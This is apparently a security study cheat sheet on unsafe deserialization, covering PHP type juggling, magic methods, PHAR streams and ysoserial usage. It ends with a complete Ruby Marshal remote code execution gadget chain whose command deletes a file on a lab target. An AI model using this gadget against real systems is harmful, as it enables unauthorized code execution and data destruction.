# Unsafe Deserialization

## Type Juggling

PHP does not require explicit type definition in variable declaration. In this case, the type of a variable is determined by the value it stores, by the use of the loose comparison operator `==`. 

An attacker can abuse this behaviour in order to bypass restrictions or elevate privileges:

```php
"5" == 5 // True

0 == 0.0 // True

5 == "5 and a string" // True for PHP < 8

0 == "String without numbers" // True for PHP < 8
```

Note: from PHP 8.0 some loose comparisons are treated differently: [PHP 8.0 Backward Incompatible Changes](https://www.php.net/manual/en/migration80.incompatible.php)

## Magic Methods

Magic methods are a special subset of methods that you do not have to explicitly invoke. Instead, they are invoked automatically whenever a particular event or scenario occurs.

Some languages have magic methods that are invoked automatically **during** the deserialization process. For example, PHP's `unserialize()` method looks for and invokes an object's `__wakeup()` magic method.
Java deserialization, the same applies to the `ObjectInputStream.readObject()`.

References:

- [PHP Magic Methods](https://www.php.net/manual/en/language.oop5.magic.php)
- [Java Magic Methods](https://dev.to/njnareshjoshi/java-serialization-magic-methods-and-their-uses-with-example-4beo)
- [Python Magic Methods](https://medium.com/@ayeshasidhikha188/a-journey-through-pythons-magic-methods-a35c79b856c7)

## PHAR

When dealing with user input passed to function such as `include()` , `fopen()`or `file_exists()`, **if an arbitrary file upload** is possible, an attacker can upload an evil `PHAR` archive to the server and abuse the implicit metadata deserialization by using the`phar://` stream.

Useful resources:

- [PHAR-JPEG Polyglot](https://github.com/kunte0/phar-jpg-polyglot)
- [PHPGCC](https://github.com/ambionics/phpggc)
## ysoserial

 From Java versions 16 and above, you need to set a series of command-line arguments for Java to run ysoserial:
 
```shell
java --add-opens=java.xml/com.sun.org.apache.xalan.internal.xsltc.trax=ALL-UNNAMED --add-opens=java.xml/com.sun.org.apache.xalan.internal.xsltc.runtime=ALL-UNNAMED  --add-opens=java.base/java.net=ALL-UNNAMED --add-opens=java.base/java.util=ALL-UNNAMED -jar ysoserial-all.jar [payload] '[command]'
```

The `URLDNS` chain triggers a DNS lookup for a supplied URL:

- It does not rely on the target application using a specific vulnerable library and works in **any known Java version.**

`JRMPClient` is another universal chain that you can use for initial detection:

- It causes the server to try establishing a TCP connection to the supplied IP address. This chain may be useful in environments where all outbound traffic is firewalled, including DNS lookups.
## Ruby

Universal RCE Gadget for  Ruby <= 3.0.2:

```ruby
# Autoload the required classes
Gem::SpecFetcher
Gem::Installer

require 'base64'
# prevent the payload from running when we Marshal.dump it
module Gem
  class Requirement
    def marshal_dump
      [@requirements]
    end
  end
end

wa1 = Net::WriteAdapter.new(Kernel, :system)

rs = Gem::RequestSet.allocate
rs.instance_variable_set('@sets', wa1)
rs.instance_variable_set('@git_set', "rm /home/carlos/morale.txt")

wa2 = Net::WriteAdapter.new(rs, :resolve)

i = Gem::Package::TarReader::Entry.allocate
i.instance_variable_set('@read', 0)
i.instance_variable_set('@header', "aaa")


n = Net::BufferedIO.allocate
n.instance_variable_set('@io', i)
n.instance_variable_set('@debug_output', wa2)

t = Gem::Package::TarReader.allocate
t.instance_variable_set('@io', n)

r = Gem::Requirement.allocate
r.instance_variable_set('@requirements', t)

payload = Marshal.dump([Gem::SpecFetcher, Gem::Installer, r])
puts Base64.encode64(payload)
```